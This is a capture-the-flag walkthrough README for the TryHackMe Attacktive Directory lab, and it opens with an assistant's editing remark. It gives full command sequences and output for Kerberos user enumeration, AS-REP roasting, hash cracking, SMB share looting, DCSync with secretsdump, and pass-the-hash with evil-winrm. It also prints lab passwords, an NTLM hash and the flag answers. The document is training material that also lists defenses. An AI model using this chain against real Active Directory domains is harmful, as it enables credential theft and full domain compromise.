# TRYHACKME-ATTACKTIVE-DIRECTORY
Here's the corrected **README.md** with all `screenshots/` references removed (since screenshots were not provided). I've kept the step structure intact, noted `Not Provided` where screenshots would go, and preserved every command and output exactly as given.

---

# 🎯 TryHackMe – Attacktive Directory Lab Walkthrough

> **Lab:** Attacktive Directory (TryHackMe)
> **Difficulty:** Medium
> **Category:** Active Directory / Kerberos / Windows Exploitation
> **Status:** ✅ Completed – Administrator Access Achieved

---

## 📋 Table of Contents

1. [Lab Information](#-lab-information)
2. [Objectives](#-objectives)
3. [Tools Used](#-tools-used)
4. [Reconnaissance & Enumeration](#-reconnaissance--enumeration)
5. [Initial Access – AS-REP Roasting](#-initial-access--as-rep-roasting)
6. [Credential Cracking](#-credential-cracking)
7. [SMB Share Enumeration](#-smb-share-enumeration)
8. [Domain User Enumeration](#-domain-user-enumeration)
9. [Backup Share Access & Credential Extraction](#-backup-share-access--credential-extraction)
10. [DCSync / Secretsdump](#-dcsync--secretsdump)
11. [Pass-the-Hash & Administrator Access](#-pass-the-hash--administrator-access)
12. [Flag Retrieval](#-flag-retrieval)
13. [Attack Chain Summary](#-attack-chain-summary)
14. [Vulnerability Analysis & Findings](#-vulnerability-analysis--findings)
15. [Key Learnings](#-key-learnings)
16. [Conclusion](#-conclusion)

---

## 🧾 Lab Information

| Property | Value |
|---|---|
| **Lab Name** | Attacktive Directory |
| **Platform** | TryHackMe |
| **Target IP** | `10.49.149.134` |
| **Domain (Initial)** | `THM-AD` |
| **Domain (SMB)** | `spookysec.local` |
| **Target Type** | Windows Active Directory |
| **Initial Access** | Kerberos Enumeration → AS-REP Roasting |
| **Privilege Escalation** | DCSync / Credential Extraction |
| **Final Access** | Domain Administrator |
| **Status** | ✅ Completed |

---

## 🎯 Objectives

- Perform network reconnaissance and service enumeration against an Active Directory environment.
- Enumerate valid domain usernames via Kerberos.
- Exploit AS-REP Roasting on accounts without Kerberos pre-authentication.
- Crack recovered AS-REP hashes offline.
- Enumerate SMB shares and extract exposed credentials.
- Perform DCSync to dump domain credential hashes.
- Achieve Administrator access via Pass-the-Hash.
- Retrieve all three flags (user, backup, root).

---

## 🛠 Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port and service discovery |
| `enum4linux` | SMB / domain enumeration |
| `kerbrute` | Kerberos username enumeration |
| `impacket-GetNPUsers` | AS-REP Roasting |
| `hashcat` | Offline password cracking |
| `netexec (nxc)` | SMB share & user enumeration |
| `smbclient` | SMB share access |
| `base64` | Credential decoding |
| `impacket-secretsdump` | DCSync / NTDS extraction |
| `evil-winrm` | Remote Windows management |

---

## 🔍 Reconnaissance & Enumeration

### Step 01 – Port Scanning with Nmap

**Objective:** Identify open ports and running services on the target host.

**Command:**
```bash
nmap 10.49.149.134 -p-
```

**Important Findings:**

| Port | Service |
|---|---|
| 53 | DNS |
| 80 | HTTP |
| 88 | Kerberos |
| 135 | MSRPC |
| 139 | NetBIOS |
| 389 | LDAP |
| 445 | SMB |
| 464 | Kerberos Password |
| 593 | RPC over HTTP |
| 636 | LDAPS |
| 3268 | Global Catalog LDAP |
| 3269 | Global Catalog LDAPS |
| 3389 | RDP |
| 5985 | WinRM |

**Explanation:**
Nmap scans the target to discover which network services are listening. The presence of Kerberos (88), LDAP (389), SMB (445), and WinRM (5985) strongly indicates a Windows Active Directory Domain Controller. This gives us our attack surface: authentication services (Kerberos), directory services (LDAP), and file sharing (SMB).

**Screenshot:** Not Provided

---

### Step 02 – SMB Enumeration with enum4linux

**Objective:** Extract domain information and SMB configuration anonymously.

**Command:**
```bash
enum4linux -a 10.49.149.134
```

**Output:**
```
Domain Name: THM-AD
Domain SID: S-1-5-21-3591857110-2884097990-301047963

Server allows sessions using username '', password ''
```

**Explanation:**
`enum4linux -a` performs comprehensive enumeration of SMB and NetBIOS services. The output reveals the domain name `THM-AD`, the domain SID, and — critically — that the server allows **null sessions** (anonymous login with empty credentials). Null sessions can leak domain information without authentication.

**Screenshot:** Not Provided

---

### Step 03 – Kerberos Username Enumeration with Kerbrute

**Objective:** Identify valid domain usernames by abusing Kerberos error responses.

**Command:**
```bash
kerbrute userenum --dc 10.49.149.134 -d THM-AD userlist.txt
```

**Valid Usernames Identified:**
```
james
svc-admin
robin
administrator
backup
```

**Explanation:**
Kerbrute sends Kerberos authentication requests for each candidate username. The KDC (Key Distribution Center) responds differently for valid vs. invalid users — valid users trigger a "pre-authentication required" response, while invalid users return "principal unknown." This allows enumeration of valid accounts without any credentials.

We then create a focused list:
```bash
nano users.txt
```
Contents:
```
svc-admin
backup
Administrator
```

**Screenshot:** Not Provided

---

## 🔐 Initial Access – AS-REP Roasting

### Step 04 – AS-REP Roasting

**Objective:** Obtain crackable Kerberos AS-REP responses from accounts without pre-authentication.

**Command:**
```bash
impacket-GetNPUsers THM-AD/ \
-usersfile users.txt \
-request \
-format hashcat \
-outputfile hashes.txt \
-dc-ip 10.49.149.134
```

**Output:**
```
$krb5asrep$23$svc-admin@THM-AD:...

[-] User backup doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
```

**Explanation:**
AS-REP Roasting targets accounts configured with `UF_DONT_REQUIRE_PREAUTH` — meaning they don't require Kerberos pre-authentication. For such accounts, anyone can request an AS-REP (Authentication Service Response) encrypted with the user's password hash. That encrypted response is saved to `hashes.txt` and can be cracked offline with Hashcat.

The `svc-admin` account is vulnerable; `backup` and `Administrator` are not.

**Screenshot:** Not Provided

---

## 🔓 Credential Cracking

### Step 05 – Crack the AS-REP Hash with Hashcat

**Objective:** Recover the plaintext password from the AS-REP hash.

**Command:**
```bash
hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt
```

**Output:**
```
Hash.Mode: 18200
(Kerberos 5, etype 23, AS-REP)

Recovered: 1/1 (100.00%)
```

**Recovered Credentials:**

| Username | Password |
|---|---|
| `svc-admin` | `management2005` |

**Explanation:**
Hashcat mode `18200` corresponds to Kerberos 5 AS-REP (etype 23). Using the RockYou wordlist, the hash is cracked, revealing the plaintext password `management2005` for `svc-admin`. This is our first valid credential set.

**Screenshot:** Not Provided

---

## 📂 SMB Share Enumeration

### Step 06 – Enumerate SMB Shares with NetExec

**Objective:** List SMB shares accessible with the recovered `svc-admin` credentials.

**Command:**
```bash
nxc smb 10.49.149.134 \
-u svc-admin \
-p 'management2005' \
--shares
```

**Output:**
```
Share           Permissions

ADMIN$
backup          READ
C$
IPC$            READ
NETLOGON        READ
SYSVOL          READ
```

**Explanation:**
NetExec (formerly CrackMapExec) enumerates SMB shares using the valid credentials. The `backup` share is readable by `svc-admin` — a strong indicator of exposed backup data that may contain sensitive credentials.

**Screenshot:** Not Provided

---

## 👥 Domain User Enumeration

### Step 07 – Enumerate Domain Users

**Objective:** List all domain users via SMB.

**Command:**
```bash
nxc smb 10.49.149.134 \
-u svc-admin \
-p 'management2005' \
-d spookysec.local \
--users
```

**Important Users Identified:**
```
Administrator
Guest
krbtgt
skidy
breakerofthings
james
optional
sherlocksec
darkstar
Ori
robin
paradox
Muirland
horshark
svc-admin
backup
a-spooks
```

**Total users:** 17

**Explanation:**
Using the authenticated SMB session, NetExec queries the domain to list all user accounts. This mapping helps identify privileged accounts (like `Administrator`, `krbtgt`) and potential targets for further attacks.

**Screenshot:** Not Provided

---

## 💾 Backup Share Access & Credential Extraction

### Step 08 – Access the Backup SMB Share

**Objective:** Connect to the `backup` share and retrieve exposed files.

**Command:**
```bash
smbclient //10.49.149.134/backup -U 'spookysec.local\svc-admin'
```
Password: `management2005`

**Listing files:**
```
smb: \> ls
```

**Found file:**
```
backup_credentials.txt
```

**Download the file:**
```
smb: \> get backup_credentials.txt
smb: \> exit
```

**Read the contents:**
```bash
cat backup_credentials.txt
```

**Output:**
```
YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw
```

**Explanation:**
`smbclient` connects to the `backup` share using `svc-admin` credentials. Inside, `backup_credentials.txt` contains a Base64-encoded string — likely credentials for the `backup` account.

**Screenshot:** Not Provided

---

### Step 09 – Decode Backup Credentials

**Objective:** Decode the Base64 string to obtain plaintext credentials.

**Command:**
```bash
echo 'YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw' | base64 -d
```

**Output:**
```
backup@spookysec.local:backup2517860
```

**Recovered Credentials:**

| Username | Password |
|---|---|
| `backup` | `backup2517860` |

**Explanation:**
The file was simply Base64-encoded (not encrypted). Decoding reveals the `backup` account's email/username and password. This gives us a second, more privileged credential set.

**Screenshot:** Not Provided

---

## 🧬 DCSync / Secretsdump

### Step 10 – Dump Domain Credentials with Secretsdump

**Objective:** Extract domain credential hashes using the `backup` account's replication privileges.

**Command:**
```bash
impacket-secretsdump \
'spookysec.local/backup:backup2517860'@10.49.149.134
```

**Important Output:**
```
[*] Dumping Domain Credentials

[*] Using the DRSUAPI method to get NTDS.DIT secrets

Administrator:500:...:0e0363213e37b94221497260b0bcb4fc:::
```

**Recovered Administrator NTLM Hash:**
```
0e0363213e37b94221497260b0bcb4fc
```

**Explanation:**
`secretsdump` abuses the DRSUAPI (Directory Replication Service) interface — the same mechanism Domain Controllers use to replicate directory data. Because the `backup` account has replication privileges (often granted to backup operators), it can request the NTDS.dit secrets, including the NTLM hash for the `Administrator` account.

> ⚠️ **Note:** An initial RPC access-denied message does not mean the operation failed — the DRSUAPI method can still succeed.

**Screenshot:** Not Provided

---

## 🚀 Pass-the-Hash & Administrator Access

### Step 11 – Pass-the-Hash with Evil-WinRM

**Objective:** Authenticate as Administrator using the recovered NTLM hash.

**Command:**
```bash
evil-winrm -i 10.49.149.134 \
-u Administrator \
-H 0e0363213e37b94221497260b0bcb4fc
```

**Successful Connection:**
```
Evil-WinRM shell v3.9

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

**Verify current user:**
```
whoami
```

**Output:**
```
thm-ad\administrator
```

**Explanation:**
Pass-the-Hash (PtH) allows authentication using an NTLM hash directly — no plaintext password needed. Evil-WinRM uses WinRM (port 5985) to establish a PowerShell remoting session. With the Administrator hash, we gain full domain administrative access.

**Screenshot:** Not Provided

---

## 🏁 Flag Retrieval

### Step 12 – Retrieve All Flags

**User Flag – svc-admin:**
```powershell
Get-Content C:\Users\svc-admin\Desktop\user.txt.txt
```
**Flag:**
```
TryHackMe{K3rb3r0s_Pr3_4uth}
```

**Backup Flag:**
```powershell
Get-Content C:\Users\backup\Desktop\PrivEsc.txt
```
**Flag:**
```
TryHackMe{B4ckM3UpSc0tty!}
```

**Administrator Flag:**
```powershell
Get-Content C:\Users\Administrator\Desktop\root.txt
```
**Flag:**
```
TryHackMe{4ctiveD1rectoryM4st3r}
```

**Screenshot:** Not Provided

---

## 📊 Final Flags

| Account | Status | Flag |
|---|---|---|
| `svc-admin` | ✅ Found | `TryHackMe{K3rb3r0s_Pr3_4uth}` |
| `backup` | ✅ Found | `TryHackMe{B4ckM3UpSc0tty!}` |
| `Administrator` | ✅ Found | `TryHackMe{4ctiveD1rectoryM4st3r}` |

---

## 🔗 Attack Chain Summary

```
Nmap Scanning
      │
      ▼
SMB Enumeration
      │
      ▼
Kerberos Username Enumeration
      │
      ▼
AS-REP Roasting
      │
      ▼
Hashcat Password Cracking
      │
      ▼
svc-admin Credentials
      │
      ▼
SMB Share Enumeration
      │
      ▼
Backup Credentials Discovery
      │
      ▼
Base64 Decoding
      │
      ▼
backup Credentials
      │
      ▼
Secretsdump / DRSUAPI
      │
      ▼
Administrator NTLM Hash
      │
      ▼
Pass-the-Hash
      │
      ▼
Evil-WinRM
      │
      ▼
Administrator Access
      │
      ▼
Retrieve All Flags
```

---

## 🛡 Vulnerability Analysis & Findings

| # | Vulnerability | Severity | Impact |
|---|---|---|---|
| 1 | **Null SMB Sessions Enabled** | Medium | Anonymous enumeration of domain info |
| 2 | **AS-REP Roasting (svc-admin)** | High | Offline password cracking → credential compromise |
| 3 | **Weak Password (`management2005`)** | Medium | Cracked via RockYou wordlist |
| 4 | **Exposed Backup Share** | High | Credentials stored in plaintext (Base64) in SMB share |
| 5 | **Excessive Replication Privileges (`backup`)** | Critical | DCSync → full domain credential dump |
| 6 | **Reversible Base64 Storage** | Medium | Credentials trivially decoded |
| 7 | **Pass-the-Hash Possible** | High | NTLM hash reused as authentication token |

---

## 💡 Key Learnings

| Tool / Technique | Purpose |
|---|---|
| Nmap | Port and service discovery |
| enum4linux | SMB enumeration |
| Kerbrute | Active Directory username enumeration |
| AS-REP Roasting | Obtain crackable Kerberos responses |
| Hashcat | Offline password cracking |
| NetExec | SMB share and user enumeration |
| smbclient | Access SMB shares |
| Base64 | Decode encoded credentials |
| Secretsdump | Extract domain credential hashes |
| Pass-the-Hash | Authenticate using an NTLM hash |
| Evil-WinRM | Remote Windows management |

### Important Active Directory Concepts

1. **Kerberos** — Authentication protocol used in Active Directory.
2. **AS-REP Roasting** — Exploits accounts configured without Kerberos pre-authentication.
3. **SMB** — Network file-sharing protocol.
4. **NTDS.dit** — Active Directory database containing directory information and credential-related data.
5. **DRSUAPI** — Directory replication interface used to replicate directory data.
6. **DCSync** — Technique abusing directory replication privileges to retrieve credential data.
7. **Pass-the-Hash** — Authentication using an NTLM hash instead of the plaintext password.
8. **WinRM** — Windows remote management protocol.

---

## ✅ Conclusion

The **Attacktive Directory** lab demonstrated a realistic Active Directory attack chain starting from zero knowledge and ending in full Domain Administrator access. Key takeaways:

- **Anonymous SMB sessions** and **Kerberos username enumeration** provide initial reconnaissance.
- **AS-REP Roasting** is a powerful attack against misconfigured accounts lacking pre-authentication.
- **Credential hygiene matters** — weak passwords and Base64 "encoding" are trivially defeated.
- **Replication privileges are dangerous** — accounts with DCSync rights can dump the entire domain.
- **Pass-the-Hash** turns a single credential leak into full compromise.

This lab reinforces why **least privilege**, **strong password policies**, **Kerberos pre-authentication enforcement**, and **monitoring of DRSUAPI replication requests** are critical defenses in Active Directory environments.

